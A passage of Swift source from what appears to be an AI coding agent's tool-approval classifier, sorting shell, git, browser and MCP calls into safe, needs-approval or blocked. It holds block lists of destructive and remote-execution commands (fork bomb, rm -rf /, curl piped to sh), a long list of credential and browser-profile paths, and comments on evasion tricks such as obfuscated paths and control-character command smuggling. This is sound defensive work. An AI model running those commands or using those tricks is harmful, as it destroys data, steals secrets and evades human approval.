            // its text AND presses Enter, so the agent never needs a bare Enter to run text the user approved), and
            // `up` / `down` recall shell history into that line: `up` then `enter` re-ran the previous command, or
            // answered a pending [Y/n] prompt, with no approval for the text that actually ran. `tab` completes into the
            // line (and `ctrl-r`, `ctrl-p`, `ctrl-n` recall history) for the same reason.
            let navigation: Set<String> = ["escape", "esc", "backspace", "delete", "space",
                                           "left", "right", "home", "end", "pageup", "pagedown",
                                           "ctrl-c", "ctrl-l", "ctrl-z", "ctrl-d", "eof"]
            if navigation.contains(key) {
                return .safe(reason: "Navigation/interrupt key")
            }
            if ["enter", "return", "cr", "up", "down", "tab"].contains(key) {
                return .needsApproval(reason: "\(key) can submit or recall a command line the approval card never showed (up/down recall shell history, enter runs the line)")
            }
            return .needsApproval(reason: "Key may trigger an action in the foreground program")
        }

        // Git
        if tool.hasPrefix("git_") {
            return classifyGit(call, full: false)
        }

        // Browser
        if tool.hasPrefix("browser_") {
            return classifyBrowser(call, context: context)
        }

        // MCP — untrusted external surface
        if tool.hasPrefix("mcp:") {
            return .needsApproval(reason: "External MCP tools always require approval")
        }

        // Skill load is read-only-ish but may inject instructions — already isReadOnly for skill
        return .needsApproval(reason: "No auto-approve rule for \(tool)")
    }

    // MARK: Full-mode promotions

    private static func classifyFullPromotion(
        _ call: ToolCall,
        context: ToolSafetyContext,
        priorReason: String
    ) -> ToolSafetyVerdict? {
        if call.tool == "run_command", let cmd = call.parameters["command"] {
            // The Smart pass already said "ask" because the command names a
            // credentials path; a whitelisted binary must not undo that
            // (`cat ~/.aws/credentials` is `cat`).
            if context.envProtection && commandMentionsCredentialPath(cmd) { return nil }
            if PersistenceTargets.mention(in: cmd) != .none { return nil }
            // Whitelisted binaries run unattended only inside the seatbelt, and only on paths that
            // stay in the workspace (an expansion the scanner cannot resolve is never promoted).
            guard context.shellConfined, pathAudit(cmd, context: context).staysInWorkspace else { return nil }
            // Every segment of a compound command gets the same scrutiny; a
            // whitelisted first word must not carry a dangerous second one.
            guard let segments = shellSegments(cmd) else { return nil }
            if segments.count > 1 {
                for segment in segments where !isTrivialShellSegment(segment, context: context) {
                    if case .safe = classifyShell(segment, context: context, full: true) { continue }
                    if context.isDangerousBinary(shellBinary(segment)) { return nil }
                    if !context.isWhitelistedBinary(shellBinary(segment))
                        || matchesAny(segment, patterns: elevatedRiskShellPatterns) { return nil }
                }
                return .safe(reason: "Full Auto: every pipeline segment is safe")
            }
            let binary = shellBinary(cmd)
            if context.isDangerousBinary(binary) {
                return nil // keep needsApproval
            }
            if hasAssignmentPrefix(cmd) { return nil }
            // `git log --output=Package.swift` writes git's text (commit messages an attacker chose) into a file: a build
            // configuration or a script becomes a program. The seatbelt only guards `.git`, so this one asks (round 10).
            if binary == "git", let words = ShellWords.split(cmd), words.contains(where: { w in
                guard w.text.hasPrefix("--") else { return false }
                let name = w.text.split(separator: "=", maxSplits: 1).first.map(String.init) ?? w.text
                return name.count >= 4 && "--output".hasPrefix(name)
            }) { return nil }
            if context.isWhitelistedBinary(binary),
               !matchesAny(cmd, patterns: elevatedRiskShellPatterns) {
                return .safe(reason: "Full Auto: whitelisted binary '\(binary)' without elevated-risk flags")
            }
            if isSafeLocalBuildOrTest(cmd), context.shellConfined {
                return .safe(reason: "Full Auto: local build/test command")
            }
        }
        if call.tool == "git_push" || call.tool == "git_pull" {
            // Non-force only — hardBlock already catches force.
            return .safe(reason: "Full Auto: non-force git remote \(call.tool)")
        }
        if call.tool == "git_checkout" {
            return .safe(reason: "Full Auto: branch checkout")
        }
        if call.tool.hasPrefix("mcp:") {
            return nil // never promote MCP
        }
        _ = priorReason
        return nil
    }

    // MARK: Shell classification

    private static func classifyShell(_ command: String, context: ToolSafetyContext, full: Bool) -> ToolSafetyVerdict {
        let cmd = command.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !cmd.isEmpty else { return .needsApproval(reason: "Empty command") }
        if context.envProtection && commandMentionsCredentialPath(cmd) {
            return .needsApproval(reason: "Command touches a credentials or secrets path")
        }
        if PersistenceTargets.mention(in: cmd) != .none {
            return .needsApproval(reason: "Command names a startup file, LaunchAgent, git config, ssh or /etc location")
        }
        let audit = pathAudit(cmd, context: context)
        if let why = audit.cannotJudge {
            return .needsApproval(reason: "\(why); it needs review")
        }
        if !audit.outside.isEmpty {
            return .needsApproval(reason: "Command names a path outside the workspace: \(audit.outside[0])")
        }

        // Classify by what the shell will actually run, not by the first word.
        // `echo hi; <anything>`, `cat f | sh`, `ls $(…)` and `x > file` all
        // begin with a harmless binary.
        guard let segments = shellSegments(cmd) else {
            return .needsApproval(reason: "Command uses substitution, redirection or grouping that cannot be checked")
        }
        if segments.count != 1 || segments[0] != cmd {
            for segment in segments where !isTrivialShellSegment(segment, context: context) {
                if case .safe = classifyShell(segment, context: context, full: full) { continue }
                return .needsApproval(reason: "Part of the command needs review: \(String(segment.prefix(80)))")
            }
            if matchesAny(cmd, patterns: elevatedRiskShellPatterns) {
                return .needsApproval(reason: "Command has elevated-risk flags or network/install side effects")
            }
            return .safe(reason: "Every part of the command is safe")
        }

        let binary = shellBinary(cmd)
        if context.isDangerousBinary(binary) {
            return .needsApproval(reason: "Binary '\(binary)' is on the always-ask list")
        }
        if !context.shellConfined, matchesAny(cmd, patterns: unconfinedDependencyFetchPatterns) {
            return .needsApproval(reason: "Dependency fetch or install outside the sandbox: package scripts and build plug-ins run with your full access (not confined): \(String(cmd.prefix(80)))")
        }
        if matchesAny(cmd, patterns: elevatedRiskShellPatterns) {
            return .needsApproval(reason: "Command has elevated-risk flags or network/install side effects")
        }
        if context.isSafeReadOnlyCommand(cmd) {
            return .safe(reason: "Read-only shell command")
        }
        // Everything below can run code or write files. It is only waved through when the shell
        // really runs confined (Local Sandbox seatbelt) and every path stays in the workspace.
        guard context.shellConfined, audit.staysInWorkspace else {
            return .needsApproval(reason: "Shell command needs review (not confined to the workspace): \(String(cmd.prefix(80)))")
        }
        if isSafeLocalBuildOrTest(cmd) {
            return .safe(reason: "Local build/test/compile command")
        }
        if full, context.isWhitelistedBinary(binary), !hasAssignmentPrefix(cmd) {
            return .safe(reason: "Whitelisted binary '\(binary)'")
        }
        // Common safe formatters / linters that write only in-tree
        if isSafeFormatterOrLinter(cmd) {
            return .safe(reason: "Local formatter/linter")
        }
        return .needsApproval(reason: "Shell command needs review: \(String(cmd.prefix(80)))")
    }

    // MARK: Git classification

    private static func classifyGit(_ call: ToolCall, full: Bool) -> ToolSafetyVerdict {
        switch call.tool {
        case "git_status", "git_log", "git_show", "git_diff":
            return .safe(reason: "Read-only git")
        case "git_add":
            if let path = call.parameters["path"], !path.isEmpty {
                return .safe(reason: "Stage local path (\(path))")
            }
            return .needsApproval(reason: "git add missing path")
        case "git_commit":
            if call.parameters["message"]?.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty != false {
                return .needsApproval(reason: "Empty commit message")
            }
            // amend is local history rewrite — allow under smart (Claude does this) but note it
            if call.parameters["amend"] == "true" {
                return .safe(reason: "Local commit amend (not pushed)")
            }
            return .safe(reason: "Local commit")
        case "git_stash":
            let action = call.parameters["action"] ?? "push"
            if action == "list" { return .safe(reason: "Stash list (read-only)") }
            if action == "drop" { return .needsApproval(reason: "Stash drop discards work") }
            return .safe(reason: "Local stash \(action)")
        case "git_checkout":
            if full { return .safe(reason: "Branch checkout") }
            // Creating a branch is low risk; switching is usually fine too in a code session
            return .safe(reason: "Local branch switch/create")
        case "git_push":
            return .needsApproval(reason: "Pushing to a remote affects shared history")
        case "git_pull":
            return .needsApproval(reason: "Pull can rewrite local state from remote")
        default:
            return .needsApproval(reason: "Unhandled git tool \(call.tool)")
        }
    }

    // MARK: Browser classification

    private static func classifyBrowser(_ call: ToolCall, context: ToolSafetyContext) -> ToolSafetyVerdict {
        switch call.tool {
        case "browser_screenshot", "browser_get_page_text", "browser_console_logs",
             "browser_resize", "browser_zoom", "browser_info", "browser_scroll",
             "browser_wait", "browser_back", "browser_forward",
             "browser_read_page", "browser_find", "browser_scroll_to", "browser_hover",
             "browser_network_log", "browser_network_body", "browser_zoom_region":
            return .safe(reason: "Read-only / navigation browser tool")
        case "browser_open":
            return classifyBrowserOpen(call.parameters["url"] ?? "", openWeb: context.openWebBrowsingEnabled)
        case "browser_tabs":
            // Listing/switching/closing tabs changes nothing on a page; opening a
            // URL in a new tab follows the same policy as browser_open.
            let action = (call.parameters["action"] ?? "list").lowercased()
            if ["create", "new", "open"].contains(action), let url = call.parameters["url"], !url.isEmpty {
                return classifyBrowserOpen(url, openWeb: context.openWebBrowsingEnabled)
            }
            return .safe(reason: "Browser tab management")
        case "browser_batch":
            // A batch is only as safe as its least-safe step.
            guard let json = call.parameters["actions"] ?? call.parameters["calls"],
                  let steps = CodeSessionManager.parseBrowserBatch(json) else {
                return .needsApproval(reason: "browser_batch actions could not be parsed")
            }
            if steps.isEmpty { return .safe(reason: "Empty browser batch") }
            for step in steps {
                if step.tool == "browser_batch" { return .needsApproval(reason: "Nested browser_batch") }
                guard step.tool.hasPrefix("browser_") else {
                    return .needsApproval(reason: "browser_batch step '\(step.tool)' is not a browser tool")
                }
                switch classifyBrowser(step, context: context) {
                case .blocked(let why): return .blocked(reason: "Batch step \(step.tool): \(why)")
                case .needsApproval(let why): return .needsApproval(reason: "Batch step \(step.tool): \(why)")
                case .safe: break
                }
            }
            return .safe(reason: "All \(steps.count) browser_batch steps are auto-safe")
        case "browser_eval", "browser_click", "browser_type", "browser_select",
             "browser_form_input", "browser_key":
            // Mutating browser actions always need a human look — especially on
            // open-web pages where the AI could submit forms or run scripts.
            return .needsApproval(reason: "Browser mutation / script can change page state")
        default:
            return .needsApproval(reason: "Unhandled browser tool")
        }
    }

    /// Safety for browser_open: workspace/loopback/CDN are safe; public HTTPS is
    /// safe only when Open Web is enabled and the host is a public HTTPS URL.
    private static func classifyBrowserOpen(_ rawURL: String, openWeb: Bool) -> ToolSafetyVerdict {
        let urlString = rawURL.trimmingCharacters(in: .whitespacesAndNewlines)
        if urlString.isEmpty {
            return .needsApproval(reason: "Missing browser URL")
        }

        // Workspace-relative paths (no scheme) are served via loopback — always safe.
        let lower = urlString.lowercased()
        let hasScheme = lower.hasPrefix("http://") || lower.hasPrefix("https://") || lower.hasPrefix("file://")
        if !hasScheme {
            return .safe(reason: "Workspace path via loopback server")
        }

        guard let url = URL(string: urlString) else {
            return .needsApproval(reason: "Invalid browser URL")
        }

        if SandboxedBrowserManager.isLoopback(url) {
            // Any service on this machine answers on loopback. Only the workspace preview
            // server is the agent's to open unasked.
            if LoopbackPorts.isTrusted(url) { return .safe(reason: "Workspace preview server") }
            return .needsApproval(reason: "Loopback port \(LoopbackPorts.port(of: url)) is not the workspace preview server; a local service there may hold data the agent should not read")
        }
        if SandboxedBrowserManager.isTrustedCDN(url) {
            return .safe(reason: "Trusted CDN navigation")
        }

        if !openWeb {
            return .needsApproval(reason: "Open Web is off — enable it in the Browser panel for public HTTPS sites")
        }
        if SandboxedBrowserManager.isSafePublicHTTPSURL(url) {
            // Round 20: an address that can carry data (query string, fragment, long path) is shown on a card, like web_fetch.
            if ToolCall.fetchURLCanCarryData(urlString) { return .needsApproval(reason: "The address carries a query, fragment or long path that could hold your data (\(url.host ?? "site")): check it before opening") }
            return .safe(reason: "Open Web public HTTPS (\(url.host ?? "site"))")
        }
        if url.scheme?.lowercased() == "http" {
            return .needsApproval(reason: "Open Web is HTTPS-only for public sites")
        }
        if let host = url.host, SandboxedBrowserManager.isPrivateOrLocalNetworkHost(host) {
            return .blocked(reason: "Private/LAN host blocked (\(host))")
        }
        return .needsApproval(reason: SandboxedBrowserManager.rejectionReason(for: urlString, openWebEnabled: openWeb))
    }

    // MARK: Pattern helpers

    /// Patterns that must never be auto-approved (and many hard-blocked at the shell layer).
    private static let hardBlockedCommandPatterns: [NSRegularExpression] = compile([
        #"rm\s+(-[a-zA-Z]*r[a-zA-Z]*f|-[a-zA-Z]*f[a-zA-Z]*r)\s+/"#,
        #"rm\s+-rf\s+~"#,
        #"sudo\s+rm\s+"#,
        #":\(\)\s*\{\s*:\|:\s*&\s*\}\s*;"#,  // fork bomb
        #"mkfs\."#,
        #"dd\s+if=/dev/"#,
        #">\s*/dev/sd"#,
        #"curl\s+[^\n|]*\|\s*(ba)?sh"#,
        #"wget\s+[^\n|]*\|\s*(ba)?sh"#,
        #"curl\s+[^\n|]*\|\s*python"#,
        #"git\s+push\s+(?:[^\n]*\s)?--force"#,
        #"git\s+push\s+(?:[^\n]*\s)?-[a-z]*f"#,      // -f, -fu, -uf (also as the FIRST argument: round 11)
        #"git\s+push\s+(?:[^\n]*\s)?\+\S"#,         // +refspec forces
        #"git\s+push\s+(?:[^\n]*\s)?:\S"#,          // :branch deletes
        #"git\s+reset\s+--hard"#,
        #"git\s+clean\s+-[a-zA-Z]*f"#,
    ])

    /// Dependency fetch / install commands. Outside the sandbox their package scripts and build plug-ins run with the
    /// person's full access, so a held card says so (round 20).
    private static let unconfinedDependencyFetchPatterns: [NSRegularExpression] = compile([
        #"\bswift\s+package\s+(resolve|update)\b"#,
        #"\bswift\s+(build|test|run)\b"#,
        #"\bxcodebuild\b.*-resolvePackageDependencies"#,
        #"\b(npm|yarn|pnpm)\s+(install|i|add|ci)\b"#,
        #"\bpip3?\s+install\b"#,
        #"\bgem\s+install\b|\bbundle\s+install\b"#,
        #"\bpod\s+(install|update)\b"#,
        #"\bcargo\s+(fetch|build|install)\b"#,
        #"\bgo\s+(get|mod\s+download)\b"#,
        #"\bgit\s+clone\b"#,
    ])

    /// Elevated risk — always ask under Smart (Full may still refuse some).
    private static let elevatedRiskShellPatterns: [NSRegularExpression] = compile([
        #"\bsudo\b"#,
        #"\brm\s+"#,
        #"\bmv\s+"#,
        #"\bchmod\b"#,
        #"\bchown\b"#,
        #"\bkill(all)?\b"#,
        #"\bcurl\b"#,
        #"\bwget\b"#,
        #"\bssh\b"#,
        #"\bscp\b"#,
        #"\brsync\b"#,
        #"\bnpm\s+(publish|unpublish)\b"#,
        #"\bpip[3]?\s+install\b"#,
        #"\bnpm\s+install\s+-g\b"#,
        #"\bbrew\s+install\b"#,
        #"\bapt(-get)?\s+install\b"#,
        #"\bdocker\s+(system\s+prune|rmi|volume\s+rm)\b"#,
        #"\blaunchctl\b"#,
        #"\bosascript\b"#,
        #"\bopen\s+"#,
        #">\s*/etc/"#,
        #">\s*/usr/"#,
        #"\beval\s+"#,
        #"\bbase64\s+-d\b"#,
        #"\bnc\s+"#,
        #"\bnmap\b"#,
    ])

    private static func isSafeLocalBuildOrTest(_ command: String) -> Bool {
        let c = command.trimmingCharacters(in: .whitespaces)
        let prefixes = [
            "swift build", "swift test", "swift package resolve",
            "xcodebuild ", "xcodebuild\t",
            "cargo build", "cargo test", "cargo check", "cargo clippy", "cargo fmt",
            "go build", "go test", "go vet", "go fmt",
            "npm test", "npm run test", "npm run build", "npm run lint", "npm run typecheck",
            "npx tsc", "npx eslint", "npx prettier", "npx jest", "npx vitest",
            "yarn test", "yarn build", "yarn lint",
            "pnpm test", "pnpm build", "pnpm lint",
            "pytest", "python -m pytest", "python3 -m pytest",
            "ruff check", "ruff format",
            "make test", "make build", "make check",
            "cmake --build", "ninja",
            "dotnet build", "dotnet test",
            "bundle exec rspec", "bundle exec rake test"
        ]
        let lower = c.lowercased()
        // Reject if install/publish sneaks in
        if matchesAny(c, patterns: elevatedRiskShellPatterns) { return false }
        // A runner told which file/project/config to load runs a file the agent may have just written
        // (`make test -f rules.mk`, `cargo build --manifest-path x.toml`, `npx jest --config=c.js`): such
        // options, and an expansion that could spell one, are never auto-approved.
        guard let words = ShellWords.split(c) else { return false }
        let fileOptions: Set<String> = ["-f", "--file", "--makefile", "--config", "--manifest-path", "--project", "-project",
                                        "-workspace", "-xcconfig", "-xctestrun", "--rootdir", "--require", "--import",
                                        "--loader", "--plugin", "--setup", "--preset", "--userconfig", "--globalconfig",
                                        "--tsconfig", "--configfile"]
        for w in words.dropFirst() {
            if w.hasVariable || w.expands { return false }
            let t = w.text.lowercased()
            let name = t.split(separator: "=", maxSplits: 1).first.map(String.init) ?? t
            if fileOptions.contains(name) || name.hasPrefix("--config") || name.hasPrefix("--manifest") { return false }
            // A build or project file named as an argument (`dotnet build x.csproj`, `ninja -f b.ninja`).
            if !t.hasPrefix("-") || t.contains("="), CodeSessionManager.isExecutableToolConfig(t.split(separator: "=").last.map(String.init) ?? t) { return false }
        }
        // The prefix must end at a word: `npx eslint-evil --yes` is not `npx eslint`
        // (npx fetches and runs the package of that name), `npm run testx` is not `npm test`.
        return prefixes.contains { raw in
            let prefix = raw.trimmingCharacters(in: .whitespaces)
            guard lower.hasPrefix(prefix) else { return false }
            let rest = lower.dropFirst(prefix.count)
            return rest.isEmpty || rest.first == " " || rest.first == "\t"
        }
    }

    private static func isSafeFormatterOrLinter(_ command: String) -> Bool {
        let lower = command.trimmingCharacters(in: .whitespaces).lowercased()
        let bins = ["gofmt", "rustfmt", "prettier", "clang-format", "swift-format", "black", "ruff", "eslint", "ktlint"]
        // The literal first word: `shellBinary` looks past `VAR=val` and `env`, and
        // `NODE_OPTIONS=--require=./x.js prettier .` is a program the agent chose.
        let binary = ((lower.components(separatedBy: .whitespaces).first ?? "") as NSString).lastPathComponent
        return bins.contains(binary) && !matchesAny(command, patterns: elevatedRiskShellPatterns)
            || lower == "swift format" || lower.hasPrefix("swift format ")
    }

    /// Whether opening this file with its default app can RUN it. Judged as an allowlist (round 9): the file types that a
    /// viewer only shows are listed, and everything else (`.workflow`, `.pkg`, `.webloc`, `.shortcut`, an unknown
    /// extension, none at all, whose execute bit this scanner cannot see) is asked about. A denylist of program types
    /// misses the next one Launch Services learns to run (`x.terminal` is a plist with a CommandString).
    static func opensAsProgram(_ path: String) -> Bool {
        let ext = (path as NSString).pathExtension.lowercased()
        return !passiveDocumentExtensions.contains(ext)
    }

    /// What the path really is (round 10). The extension check is lexical, but Launch Services decides by the real file: a tracked
    /// symlink `notes.txt -> scripts/build` (git keeps symlinks and the execute bit) is a `.txt` here and a program there. A
    /// symlink, a folder (an app or package bundle) or any file with an execute bit is asked about, and so is a symlink target
    /// whose own extension is not passive. A path that cannot be found under any root is judged by its extension alone (the
    /// executor then reports "not found").
    static func opensAsProgramOnDisk(_ path: String, roots: [String]) -> Bool {
        let fm = FileManager.default
        // Round 11: an absolute workspace path is used as it is (`isPathConfined` accepts it); only a relative one is joined to a root. The
        // join of both made `/ws//ws/notes.txt`, which does not exist, and the loop fell through to the extension check alone.
        let candidates = path.hasPrefix("/") ? [path] : roots.map { ($0.hasSuffix("/") ? $0 : $0 + "/") + path }
        for full in candidates {
            var st = stat()
            guard lstat(full, &st) == 0 else { continue }
            if (st.st_mode & S_IFMT) == S_IFLNK { return true }
            if (st.st_mode & S_IFMT) == S_IFDIR { return true }
            if st.st_mode & 0o111 != 0 { return true }
            let real = (try? fm.destinationOfSymbolicLink(atPath: full)) ?? ""
            if !real.isEmpty && opensAsProgram(real) { return true }
            // A parent folder that is a symlink: the resolved file is judged too.
            let resolved = URL(fileURLWithPath: full).resolvingSymlinksInPath().path
            if opensAsProgram(resolved) { return true }
            var st2 = stat()
            if stat(resolved, &st2) == 0, st2.st_mode & 0o111 != 0 { return true }
        }
        return false
    }

    static let passiveDocumentExtensions: Set<String> = [
        "txt", "md", "markdown", "rtf", "log", "csv", "tsv", "json", "pdf", "html", "htm",
        "png", "jpg", "jpeg", "gif", "webp", "heic", "heif", "tif", "tiff", "bmp", "ico",
        "mp3", "m4a", "wav", "aac", "flac", "mp4", "mov", "m4v",
    ]

    /// Whether any word of a shell command names a credential or secrets path:
    /// the file patterns the file tools protect, plus the per-user credential
    /// folders (`~/.ssh`, `~/.aws`, `~/.gnupg`, kube/docker config, Keychains).
    /// The shell removes quotes and backslashes and expands globs before the
    /// program sees a path, so `~/.s""sh/id_rsa`, `~/.s\sh/id_rsa` and
    /// `~/.s?h/id_*` are all the same file; each is checked in the form the
    /// shell would hand over, and a glob is checked against the names it could match.
    static func commandMentionsCredentialPath(_ rawCommand: String) -> Bool {
        let command = ShellWords.removingLineContinuations(rawCommand)
        let cleaned = command.filter { !"'\"\\".contains($0) }
        // `$@` and `$*` expand to nothing in a command line, so `~/.a$@ws/credentials`
        // is `~/.aws/credentials`: the words are also read with them taken out.
        let withoutEmptyParams = cleaned.replacingOccurrences(of: "$@", with: "").replacingOccurrences(of: "$*", with: "")
        var texts: [String] = [command]
        for t in [cleaned, withoutEmptyParams] where !texts.contains(t) { texts.append(t) }
        // `~/.aw$9s/credentials`: references that expand to nothing, deleted before the quotes go.
        let stripped = ShellWords.deletingExpansions(command)
        let strippedClean = stripped.filter { !"'\"\\".contains($0) }
        for t in [stripped, strippedClean] where !texts.contains(t) { texts.append(t) }
        for text in texts where credentialWordCheck(text) { return true }
        let separators = CharacterSet.whitespacesAndNewlines.union(CharacterSet(charactersIn: ";|&<>()=:,`"))
        for text in [cleaned, withoutEmptyParams, strippedClean] {
            for word in text.components(separatedBy: separators) where !word.isEmpty {
                if word.contains(where: { "*?[".contains($0) }) && globCouldNameCredential(word) { return true }
            }
        }
        return false
    }

    /// Per-user credential folders and files. Matched as a whole path part
    /// (`.kube/config` after a `cd ~`, not only `~/.kube/config`).
    private static let credentialFolders = [
        ".ssh", ".aws", ".gnupg", ".kube", ".docker/config.json", ".config/gcloud", ".config/gh", ".config/op",
        "library/keychains", ".git-credentials", ".netrc", ".azure", ".oci", ".password-store", ".vault-token",
        ".terraform.d/credentials", ".config/git/credentials", ".config/doctl", ".npmrc", ".pypirc",
        "library/cookies", ".zsh_history", ".bash_history",
        // Personal data stores and browser profiles (cookies, saved logins, history).
        "library/messages", "library/mail", "library/safari", "library/group containers", "library/containers",
        "library/application support/addressbook", "library/application support/com.apple.tcc",
        "library/application support/google/chrome", "library/application support/chromium",
        "library/application support/firefox", "library/application support/microsoft edge",
        "library/application support/brave", "library/application support/arc",
        "library/application support/vivaldi", "library/application support/com.operasoftware",
        ".mozilla", ".config/google-chrome", ".config/chromium", ".config/bravesoftware",
        // Package-registry, cloud-CLI and tool-auth files.
        ".cargo/credentials", ".config/rclone", "rclone.conf", ".claude.json", ".claude/.credentials.json",
        ".codex/auth.json", ".gemini/oauth_creds.json", ".config/azure", ".config/helm", ".config/hub",
        ".config/netlify", ".config/stripe", ".config/heroku", "_netrc", ".pgpass", ".my.cnf", ".s3cfg", ".boto",
        ".gem/credentials", ".bundle/config", ".m2/settings.xml", ".gradle/gradle.properties", ".fly/config.yml",
        ".config/pip/pip.conf", ".config/github-copilot", ".ngrok2", ".config/ngrok", ".cloudflared",
        ".config/containers/auth.json", ".config/1password", ".config/bitwarden",
    ]

    private static func credentialWordCheck(_ command: String) -> Bool {
        // Folder names with a space (`Application Support`) are split into two words
        // above; look for them in the whole text.
        let whole = command.lowercased()
        for folder in credentialFolders where folder.contains(" ") && whole.contains("/" + folder) { return true }
        let separators = CharacterSet.whitespacesAndNewlines.union(CharacterSet(charactersIn: "\"'`=:,;|&<>()"))
        for word in command.components(separatedBy: separators) where !word.isEmpty {
            if isSensitiveCredentialPath(word) { return true }
            let w = word.lowercased()
            for folder in credentialFolders {
                if w == folder || w == "~/" + folder || w.hasPrefix(folder + "/") || w.hasPrefix("~/" + folder)
                    || w.contains("/" + folder) { return true }
            }
        }
        return false
    }

    /// Credential files and folders, relative to the home folder, that a glob
    /// word is tested against.
    private static let credentialSamples = [
        ".ssh", ".ssh/id_rsa", ".ssh/id_ed25519", ".ssh/id_ecdsa", ".ssh/config", ".aws", ".aws/credentials",
        ".aws/config", ".gnupg", ".gnupg/private-keys-v1.d", ".kube", ".kube/config", ".docker/config.json",
        ".config/gcloud", ".config/gcloud/credentials.db", ".config/gh", ".config/gh/hosts.yml",
        "library/keychains", "library/keychains/login.keychain-db", ".git-credentials", ".netrc", ".npmrc",
        ".pypirc", ".env", ".env.local", ".cargo/credentials", ".config/rclone", ".config/rclone/rclone.conf",
        "library/messages", "library/messages/chat.db", "library/mail", "library/safari", "library/safari/history.db",
        "library/application support/google/chrome", "library/application support/firefox", ".azure", ".pgpass",
        ".claude.json", ".codex/auth.json",
    ]

    /// Whether a shell glob (`~/.s?h/id_*`, `.ss[h]/*`, `~/.*`) can expand to a
    /// credential path. A wildcard at the start of a name never matches a dot
    /// file, as in the shell.
    static func globCouldNameCredential(_ word: String) -> Bool {
        globCouldName(word, among: credentialSamples)
    }

    /// The glob test, against any list of home-relative sample paths.
    static func globCouldName(_ word: String, among samples: [String]) -> Bool {
        let w = word.lowercased()
        let home = NSHomeDirectory().lowercased() + "/"
        var regex = "^"
        for (i, segment) in w.split(separator: "/", omittingEmptySubsequences: false).enumerated() {
            if i > 0 { regex += "/" }
            if let f = segment.first, "*?[".contains(f) { regex += "(?!\\.)" }
            var inClass = false
            for ch in segment {
                switch ch {
                case "*" where !inClass: regex += "[^/]*"
                case "?" where !inClass: regex += "[^/]"
                case "[" where !inClass: inClass = true; regex += "["
                case "]" where inClass: inClass = false; regex += "]"
                case "!" where inClass && regex.hasSuffix("["): regex += "^"
                default:
                    if inClass { regex += NSRegularExpression.escapedPattern(for: String(ch)) }
                    else { regex += NSRegularExpression.escapedPattern(for: String(ch)) }
                }
            }
        }
        regex += "$"
        guard let re = try? NSRegularExpression(pattern: regex) else { return true }
        for sample in samples {
            for prefix in ["", "~/", "$home/", "${home}/", home] {
                let candidate = prefix + sample
                if re.firstMatch(in: candidate, options: [], range: NSRange(candidate.startIndex..., in: candidate)) != nil {
                    return true
                }
            }
        }
        return false
    }

    /// A path inside a repository's own `.git` directory (config, hooks).
    /// Writing there is not an edit to the project: `core.fsmonitor`, a hook or
    /// an external diff driver turns a later `git status` or commit, which are
    /// auto-approved, into running a program the agent chose.
    static func touchesGitInternals(_ path: String) -> Bool {
        let parts = path.replacingOccurrences(of: "\\", with: "/")
            .split(separator: "/")
            .map { $0.lowercased() }
        if parts.contains(".git") { return true }
        // A repository does not have to be called `.git`: a folder holding `HEAD`,
        // `objects/` and `config` is a bare repository that git uses from inside
        // it (`cd x.git && git show` then runs the `textconv`/`fsmonitor` program
        // its `config` names). Its own files are the same kind of target.
        if parts.dropLast().contains(where: { $0.hasSuffix(".git") }) || parts.last?.hasSuffix(".git") == true { return true }
        if let name = parts.last,
           ["config", "head", "attributes", "alternates", "packed-refs", "gitdir", "commondir", "config.worktree"].contains(name) {
            return true
        }
        return false
    }

    /// File names that hold secrets. Shared by the verifier and by the tools that
    /// read files themselves (`diff_files`, `search_files`, `document_read`), so a
    /// file the verifier would hold back for approval is not one a differently
    /// named read tool hands to the model unprompted.
    static func isSensitiveCredentialPath(_ path: String) -> Bool {
        let p = path.lowercased()
        let base = (p as NSString).lastPathComponent
        if base == ".env" || base.hasPrefix(".env.") { return true }
        let names = [
            ".env", ".env.local", ".env.production", ".env.staging",
            "id_rsa", "id_ed25519", "id_ecdsa", "id_dsa", ".pem", ".key", ".p12", ".pfx", ".p8", ".keystore",
            "credentials.json", "service-account", "secrets.json",
            ".netrc", ".npmrc", ".pypirc", ".git-credentials", ".htpasswd", "aws/credentials", "gcloud/credentials",
            ".cargo/credentials", "rclone.conf", ".pgpass", ".claude.json", ".claude/.credentials.json",
            ".codex/auth.json", ".docker/config.json", "gh/hosts.yml", ".config/gcloud/", ".ssh/", ".gnupg/", ".aws/",
            ".kube/config", "library/messages/", "library/mail/", "library/safari/", "library/keychains/",
            "library/cookies/", "application support/google/chrome/", "application support/firefox/",
            ".keychain-db", ".keychain", ".kdbx", "authorized_keys",
        ]
        if names.contains(where: { p.hasSuffix($0) || p.contains("/\($0)") || p == $0 }) {
            return true
        }
        // bare extension checks
        for ext in [".pem", ".key", ".p12", ".pfx", ".jks"] {
            if p.hasSuffix(ext) { return true }
        }
        return false
    }

    /// Segments that change nothing: `true`/`:`, and `cd <one relative operand>` that resolves (symlinks
    /// followed) inside a workspace, when the shell really runs confined. A bare `cd` goes HOME, `cd -`, `cd -P`,
    /// `cd ''`, `pushd` and `popd` go anywhere, and in an UNCONFINED shell (the Terminal tab, Extended mode) the
    /// words that follow a `cd` are resolved from a folder this scanner does not track (`cd lnk && cat secret`
    /// where `lnk` leaves the workspace), so there a `cd` is a command like any other.
    static func isTrivialShellSegment(_ segment: String, context: ToolSafetyContext) -> Bool {
        let t = segment.trimmingCharacters(in: .whitespaces)
        if t == "true" || t == ":" { return true }
        guard let words = ShellWords.split(t), words.first?.text == "cd" else { return false }
        guard context.shellConfined, words.count == 2 else { return false }
        let w = words[1]
        guard !w.expands, !w.hasVariable, !w.text.isEmpty, !w.text.hasPrefix("-"), !w.text.hasPrefix("/"),
              !w.text.hasPrefix("~"), !w.text.contains("\0") else { return false }
        return context.isPathConfined(w.text)
    }

    /// Splits a command into the simple commands the shell would run, on
    /// unquoted `;`, `&`, `&&`, `||`, `|` and newlines. Returns nil when the
    /// command contains something this classifier will not reason about:
    /// command or process substitution, grouping/subshells, a redirect other
    /// than to `/dev/null` or a descriptor (`2>&1`), or an unterminated quote.
    /// Quoted text is literal, so `grep "a;b" f` stays one segment.
    static func shellSegments(_ command: String) -> [String]? {
        let command = ShellWords.removingLineContinuations(command)
        // A control character other than tab and newline is not text: in a terminal
        // `\r` is Enter (`ls \rcurl x` types `ls`, runs it, and runs the rest as a second
        // line while this scanner saw one `ls`), ESC starts a key sequence the shell's line
        // editor acts on, and Ctrl-U/Ctrl-A/Ctrl-V rewrite what was typed. Never judged.
        if command.unicodeScalars.contains(where: { ($0.value < 0x20 && $0 != "\t" && $0 != "\n") || $0.value == 0x7f }) {
            return nil
        }
        var segments: [String] = []
        var current = ""
        var quote: Character?
        let chars = Array(command)
        var i = 0
        func flush() {
